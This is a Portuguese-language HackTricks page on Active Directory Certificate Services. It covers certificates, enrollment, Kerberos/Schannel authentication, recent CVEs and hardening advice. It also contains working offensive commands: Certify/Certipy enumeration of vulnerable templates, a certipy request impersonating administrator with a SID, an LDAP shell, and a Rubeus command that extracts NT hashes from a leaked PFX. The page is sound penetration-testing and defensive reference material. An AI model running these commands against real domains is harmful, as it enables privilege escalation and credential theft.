# <span class="translation-source-anchor" id="ad-certificates"></span>Certificados AD

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Introdução

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Componentes de um certificado

- O **titular** do certificado indica seu proprietário.
- Uma **chave pública** é associada a uma chave mantida em sigilo para vincular o certificado ao seu legítimo proprietário.
- O **período de validade**, definido pelas datas **NotBefore** e **NotAfter** , indica o tempo de vigência do certificado.
- Um **número de série** exclusivo, fornecido pela Autoridade Certificadora (CA), identifica cada certificado.
- O **emissor** refere-se à CA que emitiu o certificado.
- **SubjectAlternativeName** permite adicionar nomes ao titular, aumentando a flexibilidade de identificação.
- **Restrições básicas** indicam se o certificado é de uma CA ou de uma entidade final e definem restrições de uso.
- **Usos estendidos de chave (EKUs)** especificam as finalidades do certificado, como assinatura de código ou criptografia de e-mail, por meio de Identificadores de Objeto (OIDs).
- O **algoritmo de assinatura** especifica o método usado para assinar o certificado.
- A **assinatura**, criada com a chave privada do emissor, garante a autenticidade do certificado.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Considerações especiais

- Os **nomes alternativos do titular (SANs)** ampliam a aplicabilidade de um certificado a várias identidades, algo essencial para servidores com vários domínios. Processos seguros de emissão são fundamentais para evitar riscos de falsificação por invasores que manipulam a especificação SAN.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Autoridades certificadoras (CAs) no Active Directory (AD)

O AD CS reconhece certificados de CA em uma floresta do AD por meio de contêineres específicos, cada um com uma função própria:<sup>[[4]](#references)</sup>

- O contêiner **Certification Authorities** armazena certificados confiáveis de CA raiz.
- O contêiner **Enrolment Services** contém informações sobre CAs corporativas e seus modelos de certificado.
- O objeto **NTAuthCertificates** inclui certificados de CA autorizados para autenticação no AD.
- O contêiner **AIA (Authority Information Access)** facilita a validação da cadeia de certificados com certificados de CAs intermediárias e cruzadas.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Aquisição de certificados: fluxo de solicitação de certificado do cliente

1. O processo de solicitação começa quando os clientes localizam uma CA corporativa.
2. Após gerar um par de chaves pública e privada, é criado um CSR que contém uma chave pública e outros detalhes.
3. A AC avalia a CSR em relação aos modelos de certificado disponíveis e emite o certificado com base nas permissões do modelo.
4. Após a aprovação, a AC assina o certificado com sua chave privada e o devolve ao cliente.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Modelos de certificado

Definidos no AD, esses modelos especificam as configurações e permissões para emissão de certificados, incluindo EKUs permitidos e direitos de inscrição ou modificação, essenciais para gerenciar o acesso aos serviços de certificado.<sup>[[4]](#references)</sup>

**A versão do esquema do modelo é importante.** Os modelos legados **v1** (por exemplo, o modelo interno **WebServer** ) não têm vários controles modernos de aplicação. A pesquisa **ESC15/EKUwu** mostrou que, em **modelos v1**, um solicitante pode incluir **Políticas de Aplicativo/EKUs** na CSR que são **priorizadas em relação aos** EKUs configurados no modelo, permitindo certificados de autenticação de cliente, agente de inscrição, ou assinatura de código apenas com direitos de inscrição. Prefira **modelos v2/v3**, remova ou substitua os padrões v1 e restrinja rigorosamente os EKUs à finalidade pretendida.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Inscrição de certificados

O processo de inscrição de certificados é iniciado por um administrador que **cria um modelo de certificado**, que então é **publicado** por uma Autoridade Certificadora Empresarial (AC). Isso disponibiliza o modelo para inscrição de clientes, etapa realizada adicionando o nome do modelo ao campo `certificatetemplates` de um objeto do Active Directory.<sup>[[4]](#references)</sup>

Para que um cliente solicite um certificado, é necessário conceder **direitos de inscrição** . Esses direitos são definidos por descritores de segurança no modelo de certificado e na própria AC Empresarial. As permissões devem ser concedidas em ambos os locais para que uma solicitação seja bem-sucedida.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Direitos de inscrição no modelo

Esses direitos são especificados por meio de Entradas de Controle de Acesso (ACEs), que detalham permissões como:<sup>[[4]](#references)</sup>

- Direitos de **Certificate-Enrollment** e **Certificate-AutoEnrollment** , cada um associado a GUIDs específicos.
- **ExtendedRights**, que permite todas as permissões estendidas.
- **FullControl/GenericAll**, que fornece controle total sobre o modelo.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Direitos de inscrição na AC Empresarial

Os direitos da AC estão descritos em seu descritor de segurança, acessível pelo console de gerenciamento da Autoridade Certificadora. Algumas configurações permitem até mesmo o acesso remoto a usuários com poucos privilégios, o que pode representar um risco à segurança.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Controles adicionais de emissão

Podem ser aplicados determinados controles, como:<sup>[[4]](#references)</sup>

- **Aprovação do gerente**: coloca as solicitações em estado pendente até que sejam aprovadas por um gerente de certificados.
- **Agentes de inscrição e assinaturas autorizadas**: especificam o número de assinaturas necessárias em uma CSR e os OIDs de Política de Aplicativo exigidos.

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Métodos para solicitar certificados

Os certificados podem ser solicitados por meio de:<sup>[[4]](#references)</sup>

1. **Protocolo de inscrição de certificados do cliente Windows** (MS-WCCE), usando interfaces DCOM.
2. **Protocolo remoto ICertPassage** (MS-ICPR), por meio de pipes nomeados ou TCP/IP.
3. A **interface web de inscrição de certificados**, com a função de Inscrição Web da Autoridade de Certificação instalada.
4. O **Serviço de Inscrição de Certificados** (CES), em conjunto com o serviço de Política de Inscrição de Certificados (CEP).
5. O **Serviço de Inscrição de Dispositivos de Rede** (NDES) para dispositivos de rede, usando o Protocolo Simples de Inscrição de Certificados (SCEP).

Os usuários do Windows também podem solicitar certificados pela interface gráfica (`certmgr.msc` ou `certlm.msc`) ou por ferramentas de linha de comando (`certreq.exe` ou o comando `Get-Certificate` do PowerShell).

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Autenticação de certificados

O Active Directory (AD) oferece suporte à autenticação por certificado, utilizando principalmente os protocolos **Kerberos** e **Canal Seguro (Schannel)** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Processo de autenticação Kerberos

No processo de autenticação Kerberos, a solicitação de um usuário por um Ticket Granting Ticket (TGT) é assinada com a **chave privada** do certificado do usuário. Essa solicitação passa por várias validações no controlador de domínio, incluindo a **validade**, a **cadeia de certificação** e o **estado de revogação** do certificado. As validações também incluem verificar se o certificado vem de uma fonte confiável e confirmar a presença do emissor no **repositório de certificados NTAUTH**. Validações bem-sucedidas resultam na emissão de um TGT. O objeto **`NTAuthCertificates`** no AD, localizado em:

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

é fundamental para estabelecer a confiança na autenticação por certificado.<sup>[[4]](#references)</sup>

Desde a implementação do **KB5014754** , a autenticação moderna por certificado Kerberos trata principalmente da **robustez do mapeamento**, não apenas de EKUs.<sup>[[2]](#references)</sup> Em florestas com segurança reforçada:

- Um certificado que contenha apenas um **SAN UPN/DNS** pode não ser mais suficiente para fazer logon.
- O KDC prefere uma **associação forte**, geralmente a **extensão de segurança SID** (`1.3.6.1.4.1.311.25.2`) ou um mapeamento explícito forte em `altSecurityIdentities`.
- Se o certificado não tiver um mapeamento forte, os controladores de domínio registram o **evento 39/41 do Kdcsvc** no modo de compatibilidade e negam a autenticação no modo de aplicação.
- Em cadeias de ataque combinadas, **ESC9/ESC16** são importantes porque removem a extensão SID dos certificados emitidos; os operadores então recorrem a mapeamentos explícitos ou a formatos de SID em URL SAN, quando a cadeia de ataque permite.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Autenticação pelo Canal Seguro (Schannel)

O Schannel facilita conexões TLS/SSL seguras. Durante um handshake, o cliente apresenta um certificado que, se validado com sucesso, autoriza o acesso.<sup>[[5]](#references)</sup> O mapeamento de um certificado para uma conta do AD pode envolver a função **S4U2Self** do Kerberos ou o **Nome alternativo da entidade (SAN)** do certificado, entre outros métodos.<sup>[[4]](#references)</sup>

O Schannel também é a alternativa prática quando o **PKINIT** não está disponível. Por exemplo, se um controlador de domínio não tiver um certificado adequado de **Logon com Cartão Inteligente** , as ferramentas `certipy auth`/PKINIT podem não conseguir obter um TGT, mas o mesmo certificado ainda poderá ser usado para autenticação e operações LDAP via **LDAPS** ou **LDAP StartTLS** .

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>Enumeração dos Serviços de Certificados do AD

Os serviços de certificados do AD podem ser enumerados por meio de consultas LDAP, revelando informações sobre as **Autoridades de Certificação (CAs) corporativas** e suas configurações. Isso está acessível a qualquer usuário autenticado no domínio, sem privilégios especiais.<sup>[[4]](#references)</sup> Ferramentas como **[Certify](https://github.com/GhostPack/Certify)** e **[Certipy](https://github.com/ly4k/Certipy)** são usadas para enumeração e avaliação de vulnerabilidades em ambientes AD CS.<sup>[[6]](#references)</sup>

Os comandos para usar essas ferramentas incluem:

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Opções de enumeração do Certify e PKINIT com Rubeus

As seguintes variantes de comandos do Certify mantêm seus filtros e opções de saída distintos.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

O Rubeus também pode usar um certificado PFX protegido por senha para autenticação PKINIT e solicitar um TGT. A opção opcional `/getcredentials` solicita um tíquete de serviço U2U e tenta recuperar o hash NT da conta:<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

Para explorar modelos e CAs específicos de ESC, consulte [Escalonamento de Domínio via AD CS](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Vulnerabilidades recentes e atualizações de segurança (2022–2025)

| Ano | ID / Nome | Impacto | Principais conclusões |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – “Certificado falsificado” / ESC6 | *Escalonamento de privilégios* por falsificação de certificados de contas de máquina durante o PKINIT. | A correção está incluída nas atualizações de segurança de **10 de maio de 2022** . Os controles de auditoria e de mapeamento forte foram introduzidos por meio da **KB5014754**; os ambientes agora devem estar no modo *Aplicação total* .  |
| 2023 | **CVE-2023-35350 / 35351** | *Execução remota de código* nas funções AD CS Web Enrollment (certsrv) e CES. | As PoCs públicas são limitadas, mas os componentes vulneráveis do IIS costumam estar expostos internamente. Correção disponibilizada na terça-feira de atualizações de **julho de 2023** .  |
| 2024 | **CVE-2024-49019** – “EKUwu” / ESC15 | Em **modelos v1**, um solicitante com direitos de inscrição pode incorporar **Políticas de Aplicativo/EKUs** na CSR, que têm precedência sobre as EKUs do modelo, gerando certificados para autenticação de cliente, agente de inscrição ou assinatura de código. | Corrigido em **12 de novembro de 2024**. Substitua ou torne obsoletos os modelos v1 (por exemplo, o WebServer padrão), restrinja as EKUs à finalidade pretendida e limite os direitos de inscrição. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Cronograma de reforço da segurança da Microsoft (KB5014754)

A Microsoft introduziu uma implementação em três fases (Compatibilidade → Auditoria → Aplicação) para afastar a autenticação de certificados Kerberos de mapeamentos implícitos fracos. A partir de **11 de fevereiro de 2025**, os controladores de domínio mudam automaticamente para **Aplicação total** se o valor do Registro `StrongCertificateBindingEnforcement` não estiver definido. Posteriormente, a Microsoft atualizou o cronograma para que ainda seja possível reverter para o modo de compatibilidade até a atualização de segurança de **9 de setembro de 2025** .<sup>[[2]](#references)</sup> Os administradores devem:

1. Aplicar atualizações a todos os DCs e servidores AD CS (maio de 2022 ou posterior).
2. Monitorar os eventos de ID 39/41 para identificar mapeamentos fracos durante a fase de *Auditoria* .
3. Reemitir certificados de autenticação de cliente com a nova **extensão SID** ou configurar mapeamentos manuais fortes antes que a aplicação bloqueie os mapeamentos fracos.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Observações para operadores de florestas reforçadas

- **ESC1/ESC6, por si sós, já não contam toda a história** em ambientes de 2025 em diante. Se você solicitar um certificado para outra entidade, geralmente também precisará de um artefato de mapeamento forte, como a extensão SID ou um mapeamento explícito.
- **ESC15 (EKUwu)** é mais útil em ambientes sem patches, pois transforma modelos **v1** inofensivos, como **WebServer** , em certificados capazes de autenticação ou de atuar como agente de registro, injetando **Políticas de Aplicativo**. O Kerberos PKINIT ainda avalia EKUs, mas o **LDAP Schannel** também respeita as Políticas de Aplicativo, mantendo relevante o abuso baseado em LDAP.<sup>[[1]](#references)</sup>
- **ESC16** é uma configuração que se aplica a toda a CA: se a CA desabilitar globalmente a extensão de segurança SID, todos os certificados emitidos passarão a usar um comportamento de mapeamento mais fraco, a menos que a cadeia de ataque injete um SID usando outro formato compatível.
- **Os direitos ESC7 são distintos:** uma concessão `ManageCA` na CA pode permitir alterações em configurações como `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6), enquanto `ManageCertificates` controla a aprovação de solicitações. Uma negação explícita de direitos de gerente de certificados pode bloquear essa via de aprovação, mesmo que também haja uma permissão; avalie a ACL efetiva da CA antes de encadear configurações e modelos. Consulte [a avaliação da ACL da CA da Microsoft](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Aprimoramentos de detecção e reforço da segurança

* **Sensor AD CS do Defender para Identidade (2023-2024)** agora apresenta avaliações de postura para ESC1-ESC8/ESC11 e gera alertas em tempo real, como *“Emissão de certificado de controlador de domínio para uma entidade que não é um controlador de domínio”* (ESC8) e *“Impedir o registro de certificados com políticas de aplicativo arbitrárias”* (ESC15). Certifique-se de que os sensores estejam implantados em todos os servidores AD CS para aproveitar essas detecções.<sup>[[3]](#references)</sup>
* Desabilite ou restrinja rigorosamente a opção **“Fornecer na solicitação”** em todos os modelos; prefira valores SAN/EKU definidos explicitamente.
* Remova **Qualquer finalidade** ou **Sem EKU** dos modelos, a menos que seja absolutamente necessário (aborda cenários ESC2).
* Exija **aprovação do gerente** ou fluxos de trabalho dedicados de agente de registro para modelos confidenciais (por exemplo, WebServer / CodeSigning).
* Restrinja o registro pela Web (`certsrv`) e os pontos de extremidade CES/NDES a redes confiáveis ou proteja-os com autenticação por certificado de cliente.
* Exija criptografia no registro RPC (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`) para mitigar o ESC11 (retransmissão RPC). O sinalizador fica **ativado por padrão**, mas muitas vezes é desabilitado para clientes legados, reabrindo o risco de retransmissão.
* Proteja os **endpoints de inscrição baseados em IIS** (CES/Certsrv): desative o NTLM quando possível ou exija HTTPS + Proteção Estendida para bloquear retransmissões ESC8.

Avalie o ESC11 no host que executa a CA, que pode ser um servidor membro do domínio, e não um controlador de domínio. Leia `InterfaceFlags` da CA ativa em `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`; um valor ilegível ou ausente indica um resultado desconhecido, não prova que a criptografia RPC está desativada. Um bit `IF_ENFORCEENCRYPTICERTREQUEST` desativado é uma pista de configuração que ainda requer um endpoint RPC de inscrição acessível, credenciais que possam ser coercidas e um modelo de certificado utilizável. Para o ESC8, um desafio NTLM por HTTP, por si só, não basta: confirme se há um endpoint de inscrição funcional.

---

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [EKUwu: não é apenas mais um ESC do AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754: alterações na autenticação baseada em certificados nos controladores de domínio Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Avaliações da postura de segurança de certificados - Microsoft Defender para Identidade](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Propriedade certificada: explorando os Serviços de Certificados do Active Directory](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [O que é a autenticação de cliente SSL/TLS e como funciona?](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
